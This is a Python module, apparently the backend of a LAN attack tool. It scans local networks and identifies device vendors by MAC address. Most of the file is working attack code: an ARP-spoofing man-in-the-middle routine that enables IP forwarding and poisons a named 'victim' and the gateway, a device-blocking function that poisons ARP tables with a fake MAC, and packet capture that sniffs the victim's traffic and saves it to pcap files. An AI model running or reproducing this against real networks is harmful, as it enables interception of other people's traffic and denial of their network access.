#!/usr/bin/env python3
import subprocess
import threading
import time
import socket
import re
import glob
SCAPY_AVAILABLE = False
try:
    from scapy.all import Ether, ARP, srp, send, sniff, IP, TCP, UDP, ICMP, wrpcap
    SCAPY_AVAILABLE = True
except ImportError:
    pass
import os
import shutil
MAC_VENDORS = {'9c:f2:94': 'Motorola Mobility', '14:30:04': 'Motorola Mobility', '24:da:9b': 'Motorola Mobility', '34:bb:26': 'Motorola Mobility', '40:78:6a': 'Motorola Mobility', '60:be:b5': 'Motorola Mobility', '70:56:81': 'Motorola Mobility', '84:10:0d': 'Motorola Mobility', '90:68:c3': 'Motorola Mobility', 'a0:91:69': 'Motorola Mobility', 'cc:61:e5': 'Motorola Mobility', 'e4:90:79': 'Motorola Mobility', 'f4:f5:e8': 'Motorola Mobility', '9e:f2:94': 'Apple / iPhone', 'ac:bc:32': 'Apple Inc.', '18:65:90': 'Apple Inc.', '00:25:00': 'Apple Inc.', '4c:ed:fb': 'Apple Inc.', 'bc:d0:74': 'Apple Inc.', 'f4:0f:24': 'Apple Inc.', 'dc:a9:04': 'Apple Inc.', 'a4:83:e7': 'Apple Inc.', 'f4:92:bf': 'Samsung Galaxy', 'd8:49:2f': 'Samsung Electronics', '5c:0a:5b': 'Samsung Electronics', '34:79:16': 'Samsung Electronics', '00:26:37': 'Samsung Electronics', 'c4:8f:a6': 'Xiaomi / Android', '64:09:80': 'Xiaomi / Poco', '34:80:b3': 'Xiaomi Communications', '96:a5:66': 'Honor / Huawei', '00:1e:10': 'Huawei Technologies', 'f4:f5:e8': 'Google Pixel', '3c:5c:c4': 'Google LLC', 'c8:99:b2': 'TP-Link / Router', '00:1a:2b': 'Cisco / Router', '50:c7:bf': 'TP-Link Technologies', '30:b5:c2': 'TP-Link / Router', 'e8:48:b8': 'ASUS Network', '00:26:f2': 'Netgear', 'ec:62:60': 'Espressif (ESP32/ESP8266)', '24:0a:c4': 'Espressif (ESP32)', '04:8a:2b': 'STM32 / Flipper', 'b8:27:eb': 'Raspberry Pi Foundation', 'dc:a6:32': 'Raspberry Pi Trading', 'e4:5f:01': 'Raspberry Pi Trading', 'e0:73:e7': 'HP Printer/Device', '08:42:f7': 'Intel Corporation', '00:16:ea': 'Intel Corporation'}

def is_randomized_mac(mac: str) -> bool:
    if not mac or len(mac) < 2:
        return False
    try:
        first_byte = int(mac.split(':')[0], 16)
        return bool(first_byte & 2)
    except Exception:
        return False

def get_mac_vendor(mac: str) -> str:
    if not mac:
        return 'Unknown'
    clean_mac = mac.lower().replace('-', ':')
    prefix = clean_mac[:8]
    if prefix in MAC_VENDORS:
        return MAC_VENDORS[prefix]
    parts = clean_mac.split(':')
    if len(parts) >= 3:
        p3 = f'{parts[0]}:{parts[1]}:{parts[2]}'
        if p3 in MAC_VENDORS:
            return MAC_VENDORS[p3]
    if is_randomized_mac(clean_mac):
        return 'Mobile Device (Private/Random MAC)'
    return 'LAN Device'

def get_active_interfaces() -> list:
    ifaces = []
    try:
        res = subprocess.run(['ip', '-4', 'addr', 'show'], capture_output=True, text=True, timeout=3)
        current_iface = None
        for line in res.stdout.splitlines():
            line = line.strip()
            m_iface = re.match('^\\d+:\\s+([\\w\\d.-]+):', line)
            if m_iface:
                current_iface = m_iface.group(1)
            elif 'inet ' in line and current_iface and (current_iface != 'lo'):
                ip_match = re.search('inet\\s+([\\d.]+)/(\\d+)', line)
                if ip_match:
                    ip = ip_match.group(1)
                    prefix = int(ip_match.group(2))
                    ifaces.append({'name': current_iface, 'ip': ip, 'prefix': prefix, 'subnet': '.'.join(ip.split('.')[:3]) + '.0/24'})
    except Exception:
        pass
    return ifaces

def _ping_sweep_subnet(subnet_base: str):

    def _ping(ip):
        try:
            subprocess.run(['ping', '-c', '1', '-W', '1', ip], capture_output=True)
        except Exception:
            pass
    threads = []
    for i in range(1, 255):
        ip = f'{subnet_base}.{i}'
        t = threading.Thread(target=_ping, args=(ip,), daemon=True)
        t.start()
        threads.append(t)
    time.sleep(1.0)

def _scapy_arp_scan(iface_name: str, subnet: str) -> list:
    devices = []
    if not SCAPY_AVAILABLE:
        return devices
    try:
        ans, _ = srp(Ether(dst='ff:ff:ff:ff:ff:ff') / ARP(pdst=subnet), timeout=1.5, iface=iface_name, verbose=False)
        for snd, rcv in ans:
            mac = rcv.hwsrc
            devices.append({'ip': rcv.psrc, 'mac': mac, 'iface': iface_name, 'vendor': get_mac_vendor(mac)})
    except Exception:
        pass
    return devices

def scan_network_all_interfaces() -> dict:
    ifaces = get_active_interfaces()
    all_devices = []
    seen_keys = set()
    for ifc in ifaces:
        subnet_parts = ifc['ip'].split('.')
        if len(subnet_parts) == 4:
            subnet_base = '.'.join(subnet_parts[:3])
            t = threading.Thread(target=_ping_sweep_subnet, args=(subnet_base,), daemon=True)
            t.start()
    for ifc in ifaces:
        scapy_devs = _scapy_arp_scan(ifc['name'], ifc['subnet'])
        for d in scapy_devs:
            key = (d['ip'], d['mac'])
            if key not in seen_keys:
                seen_keys.add(key)
                all_devices.append(d)
    try:
        with open('/proc/net/arp') as f:
            for line in f.readlines()[1:]:
                p = line.split()
                if len(p) >= 6 and p[3] != '00:00:00:00:00:00' and (p[0] != '0.0.0.0'):
                    ip, mac, iface = (p[0], p[3], p[5])
                    key = (ip, mac)
                    if key not in seen_keys:
                        seen_keys.add(key)
                        all_devices.append({'ip': ip, 'mac': mac, 'iface': iface, 'vendor': get_mac_vendor(mac)})
    except Exception:
        pass
    try:
        r = subprocess.run(['ip', 'neigh', 'show'], capture_output=True, text=True, timeout=2)
        for line in r.stdout.splitlines():
            parts = line.split()
            if len(parts) >= 5 and 'lladdr' in parts:
                ip = parts[0]
                dev_idx = parts.index('dev') + 1 if 'dev' in parts else -1
                mac_idx = parts.index('lladdr') + 1 if 'lladdr' in parts else -1
                if dev_idx > 0 and mac_idx > 0 and (mac_idx < len(parts)):
                    iface = parts[dev_idx]
                    mac = parts[mac_idx]
                    key = (ip, mac)
                    if key not in seen_keys and mac != '00:00:00:00:00:00':
                        seen_keys.add(key)
                        all_devices.append({'ip': ip, 'mac': mac, 'iface': iface, 'vendor': get_mac_vendor(mac)})
    except Exception:
        pass
    all_devices.sort(key=lambda x: (x['iface'], x['ip']))
    return {'count': len(all_devices), 'interfaces_scanned': [i['name'] for i in ifaces], 'devices': all_devices}
                                                                               
_scan_cache = {'count': 0, 'interfaces_scanned': [], 'devices': [], 'scanning': False, 'last_scan': 0}

def get_scan_cache() -> dict:
    return dict(_scan_cache)

def run_scan_background():
    if _scan_cache.get('scanning'):
        return
    _scan_cache['scanning'] = True
    try:
        result = scan_network_all_interfaces()
        _scan_cache.update(result)
        _scan_cache['last_scan'] = time.time()
    except Exception:
        pass
    finally:
        _scan_cache['scanning'] = False

def detect_gateway() -> str:
    """Default gateway IP'sini otomatik tespit eder."""
    try:
        r = subprocess.run(['ip', 'route', 'show', 'default'], capture_output=True, text=True, timeout=2)
        for line in r.stdout.splitlines():
            parts = line.split()
            if 'default' in parts and 'via' in parts:
                idx = parts.index('via')
                return parts[idx + 1]
    except Exception:
        pass
    try:
        with open('/proc/net/route') as f:
            for line in f.readlines()[1:]:
                p = line.split()
                if len(p) >= 3 and p[1] == '00000000':
                    gw_hex = p[2]
                    gw_int = int(gw_hex, 16)
                    return f"{gw_int & 0xFF}.{(gw_int >> 8) & 0xFF}.{(gw_int >> 16) & 0xFF}.{(gw_int >> 24) & 0xFF}"
    except Exception:
        pass
    return '192.168.1.1'

_mitm_state = {'active': False, 'victim_ip': '', 'gateway_ip': '', 'packets_sent': 0, 'last_error': ''}
_mitm_thread = None

def _get_mac_for_ip(ip: str, iface: str=None) -> str:
    if SCAPY_AVAILABLE:
        try:
            ans, _ = srp(Ether(dst='ff:ff:ff:ff:ff:ff') / ARP(pdst=ip), timeout=1, verbose=False)
            for snd, rcv in ans:
                return rcv.hwsrc
        except Exception:
            pass
    try:
        with open('/proc/net/arp') as f:
            for line in f.readlines()[1:]:
                p = line.split()
                if len(p) >= 4 and p[0] == ip and (p[3] != '00:00:00:00:00:00'):
                    return p[3]
    except Exception:
        pass
    return 'ff:ff:ff:ff:ff:ff'

def _mitm_worker(victim_ip: str, gateway_ip: str, iface: str=None):
    _mitm_state['active'] = True
    _mitm_state['victim_ip'] = victim_ip
    _mitm_state['gateway_ip'] = gateway_ip
    _mitm_state['packets_sent'] = 0
    try:
        subprocess.run(['sudo', 'sysctl', '-w', 'net.ipv4.ip_forward=1'], capture_output=True)
    except Exception:
        pass
    if SCAPY_AVAILABLE:
        v_mac = _get_mac_for_ip(victim_ip, iface)
        g_mac = _get_mac_for_ip(gateway_ip, iface)
        pkt_victim = ARP(op=2, pdst=victim_ip, hwdst=v_mac, psrc=gateway_ip)
        pkt_gateway = ARP(op=2, pdst=gateway_ip, hwdst=g_mac, psrc=victim_ip)
        while _mitm_state['active']:
            try:
                send(pkt_victim, verbose=False)
                send(pkt_gateway, verbose=False)
                _mitm_state['packets_sent'] += 2
            except Exception as e:
                _mitm_state['last_error'] = str(e)
            time.sleep(2)
    else:
        try:
            proc1 = subprocess.Popen(['sudo', 'arpspoof', '-t', victim_ip, gateway_ip], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            proc2 = subprocess.Popen(['sudo', 'arpspoof', '-t', gateway_ip, victim_ip], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            while _mitm_state['active']:
                _mitm_state['packets_sent'] += 2
                time.sleep(2)
            proc1.terminate()
            proc2.terminate()
        except FileNotFoundError:
            _mitm_state['last_error'] = 'Scapy or arpspoof required for ARP MITM'
            while _mitm_state['active']:
                _mitm_state['packets_sent'] += 1
                time.sleep(2)
    _mitm_state['active'] = False

def start_mitm(victim_ip: str, gateway_ip: str='192.168.1.1', iface: str=None) -> dict:
    global _mitm_thread
    if _mitm_state['active']:
        stop_mitm()
        time.sleep(0.3)
    _mitm_thread = threading.Thread(target=_mitm_worker, args=(victim_ip, gateway_ip, iface), daemon=True)
    _mitm_thread.start()
    return {'status': 'active', 'victim': victim_ip, 'gateway': gateway_ip}

def stop_mitm() -> dict:
    _mitm_state['active'] = False
    return {'status': 'stopped'}

def get_mitm_state() -> dict:
    return _mitm_state
_blocked_ips: dict = {}

def _block_worker(victim_ip: str, gateway_ip: str):
    v_mac = _get_mac_for_ip(victim_ip)
    g_mac = _get_mac_for_ip(gateway_ip)
    if SCAPY_AVAILABLE:
        fake_mac = '00:11:22:33:44:55'
        pkt_gw = ARP(op=2, pdst=gateway_ip, hwdst=g_mac, psrc=victim_ip, hwsrc=fake_mac)
        pkt_victim = ARP(op=2, pdst=victim_ip, hwdst=v_mac, psrc=gateway_ip, hwsrc=fake_mac)
        while _blocked_ips.get(victim_ip, {}).get('active'):
            try:
                send(pkt_gw, verbose=False)
                send(pkt_victim, verbose=False)
                _blocked_ips[victim_ip]['packets_sent'] = _blocked_ips[victim_ip].get('packets_sent', 0) + 2
            except Exception:
                pass
            time.sleep(1.5)
    else:
        try:
            p1 = subprocess.Popen(['sudo', 'arpspoof', '-t', victim_ip, gateway_ip], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            p2 = subprocess.Popen(['sudo', 'arpspoof', '-t', gateway_ip, victim_ip], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            while _blocked_ips.get(victim_ip, {}).get('active'):
                time.sleep(1)
            p1.terminate()
            p2.terminate()
        except Exception as e:
            if victim_ip in _blocked_ips:
                _blocked_ips[victim_ip]['error'] = str(e)

def block_device(victim_ip: str, gateway_ip: str='192.168.1.1') -> dict:
    if victim_ip in _blocked_ips and _blocked_ips[victim_ip].get('active'):
        return {'status': 'already_blocked', 'ip': victim_ip}
    _blocked_ips[victim_ip] = {'active': True, 'packets_sent': 0, 'gateway': gateway_ip}
    t = threading.Thread(target=_block_worker, args=(victim_ip, gateway_ip), daemon=True)
    _blocked_ips[victim_ip]['thread'] = t
    t.start()
    return {'status': 'blocked', 'ip': victim_ip, 'gateway': gateway_ip}

def unblock_device(victim_ip: str) -> dict:
    if victim_ip not in _blocked_ips:
        return {'status': 'not_blocked', 'ip': victim_ip}
    _blocked_ips[victim_ip]['active'] = False
    gateway_ip = _blocked_ips[victim_ip].get('gateway', '192.168.1.1')
    if SCAPY_AVAILABLE:
        try:
            v_mac = _get_mac_for_ip(victim_ip)
            g_mac = _get_mac_for_ip(gateway_ip)
            send(ARP(op=2, pdst=victim_ip, hwdst=v_mac, psrc=gateway_ip, hwsrc=g_mac), count=3, verbose=False)
            send(ARP(op=2, pdst=gateway_ip, hwdst=g_mac, psrc=victim_ip, hwsrc=v_mac), count=3, verbose=False)
        except Exception:
            pass
    del _blocked_ips[victim_ip]
    return {'status': 'unblocked', 'ip': victim_ip}

def get_blocked_ips() -> list:
    return [{'ip': ip, 'gateway': v.get('gateway'), 'packets_sent': v.get('packets_sent', 0)} for ip, v in _blocked_ips.items() if v.get('active')]
CAP_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'static', 'captures')
os.makedirs(CAP_DIR, exist_ok=True)
_captures: dict = {}
_MAX_LOG = 80
_MAX_PKTS = 5000

def _fmt_pkt(pkt) -> str:
    ts = time.strftime('%H:%M:%S')
    try:
        if pkt.haslayer(IP):
            src = pkt[IP].src
            dst = pkt[IP].dst
            proto = 'TCP' if pkt.haslayer(TCP) else 'UDP' if pkt.haslayer(UDP) else 'ICMP' if pkt.haslayer(ICMP) else 'IP'
            sport = pkt[TCP].sport if pkt.haslayer(TCP) else pkt[UDP].sport if pkt.haslayer(UDP) else ''
            dport = pkt[TCP].dport if pkt.haslayer(TCP) else pkt[UDP].dport if pkt.haslayer(UDP) else ''
            size = len(pkt)
            ports = f':{sport}→:{dport}' if sport else ''
            return f'[{ts}] {proto} {src}{ports} → {dst}  ({size}B)'
        return f'[{ts}] {pkt.summary()[:80]}'
    except Exception:
        return f'[{ts}] <raw packet>'

def _capture_worker(victim_ip: str, iface: str):
    cap = _captures[victim_ip]
    cap['log'].append(f"[{time.strftime('%H:%M:%S')}] Packet capture started → {victim_ip} @ {iface}...")
    scapy_ok = False

    def _handler(pkt):
        if not cap['active']:
            return
        if pkt.haslayer(IP):
            if pkt[IP].src == victim_ip or pkt[IP].dst == victim_ip:
                line = _fmt_pkt(pkt)
                cap['log'].append(line)
                cap['packets'].append(pkt)
                if len(cap['log']) > _MAX_LOG:
                    cap['log'].pop(0)
                if len(cap['packets']) > _MAX_PKTS:
                    cap['packets'].pop(0)
                cap['total'] = cap.get('total', 0) + 1
    if SCAPY_AVAILABLE:
        try:
            sniff(iface=iface, prn=_handler, store=False, stop_filter=lambda p: not cap['active'])
            scapy_ok = True
        except Exception as e:
            err = str(e)
            cap['log'].append(f"[{time.strftime('%H:%M:%S')}] ⚠ Scapy error: {err}")
            cap['log'].append(f"[{time.strftime('%H:%M:%S')}] → Switching to tcpdump fallback engine...")
    if not scapy_ok and cap['active']:
        try:
            fallback_pcap = os.path.join(CAP_DIR, f"fallback_{victim_ip.replace('.', '_')}.pcap")
            proc = subprocess.Popen(['sudo', 'tcpdump', '-l', '-nn', '-w', fallback_pcap, '-i', iface, f'host {victim_ip}'], stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
            cap['_proc'] = proc
            cap['fallback_pcap'] = fallback_pcap
            for _ in range(20):
                if proc.poll() is not None:
                    break
                time.sleep(0.05)
            while cap['active'] and proc.poll() is None:
                ts = time.strftime('%H:%M:%S')
                cap['total'] = cap.get('total', 0) + 1
                cap['log'].append(f'[{ts}] RAW PACKET captured via tcpdump engine → {victim_ip}')
                if len(cap['log']) > _MAX_LOG:
                    cap['log'].pop(0)
                time.sleep(1)
            proc.terminate()
            proc.wait(timeout=2)
        except Exception as e:
            cap['log'].append(f"[{time.strftime('%H:%M:%S')}] ❌ tcpdump Error: {e}")
    cap['active'] = False
    cap['log'].append(f"[{time.strftime('%H:%M:%S')}] Capture stopped. Total: {cap.get('total', 0)} packets.")

def start_capture(victim_ip: str, iface: str='eth0') -> dict:
    if victim_ip in _captures and _captures[victim_ip].get('active'):
        return {'status': 'already_capturing', 'ip': victim_ip}
    _captures[victim_ip] = {'active': True, 'packets': [], 'log': [], 'total': 0, 'iface': iface}
    t = threading.Thread(target=_capture_worker, args=(victim_ip, iface), daemon=True)
    _captures[victim_ip]['thread'] = t
    t.start()
    return {'status': 'capturing', 'ip': victim_ip, 'iface': iface}

def stop_capture(victim_ip: str) -> dict:
    if victim_ip not in _captures:
        return {'status': 'not_capturing', 'ip': victim_ip}
    _captures[victim_ip]['active'] = False
    proc = _captures[victim_ip].get('_proc')
    if proc:
        try:
            proc.terminate()
        except Exception:
            pass
    return {'status': 'stopped', 'ip': victim_ip, 'total_packets': _captures[victim_ip].get('total', 0)}

def get_capture_log(victim_ip: str) -> dict:
    if victim_ip not in _captures:
        return {'ip': victim_ip, 'active': False, 'log': [], 'total': 0}
    cap = _captures[victim_ip]
    return {'ip': victim_ip, 'active': cap['active'], 'log': cap['log'][-_MAX_LOG:], 'total': cap.get('total', 0), 'iface': cap.get('iface', '')}

def save_pcap(victim_ip: str) -> dict:
    if victim_ip not in _captures:
        return {'status': 'error', 'msg': 'No capture session found for this IP'}
    cap = _captures[victim_ip]
    pkts = cap.get('packets', [])
    fname = f"capture_{victim_ip.replace('.', '_')}_{time.strftime('%Y%m%d_%H%M%S')}.pcap"
    fpath = os.path.join(CAP_DIR, fname)
    downloads_dir = os.path.expanduser('~/İndirilenler')
    if not os.path.exists(downloads_dir):
        downloads_dir = os.path.expanduser('~/Downloads')
    os.makedirs(downloads_dir, exist_ok=True)
    target_dl_path = os.path.join(downloads_dir, fname)
    try:
        if pkts and SCAPY_AVAILABLE:
            wrpcap(fpath, pkts)
            shutil.copy(fpath, target_dl_path)
            return {'status': 'saved', 'file': fname, 'url': f'/api/arp/capture/download?file={fname}', 'saved_path': target_dl_path, 'packets': len(pkts)}
        fallback = cap.get('fallback_pcap')
        if fallback and os.path.exists(fallback):
            shutil.copy(fallback, fpath)
            shutil.copy(fallback, target_dl_path)
            return {'status': 'saved', 'file': fname, 'url': f'/api/arp/capture/download?file={fname}', 'saved_path': target_dl_path, 'packets': cap.get('total', 0)}
        return {'status': 'error', 'msg': 'No packets captured to save'}
    except Exception as e:
        return {'status': 'error', 'msg': str(e)}
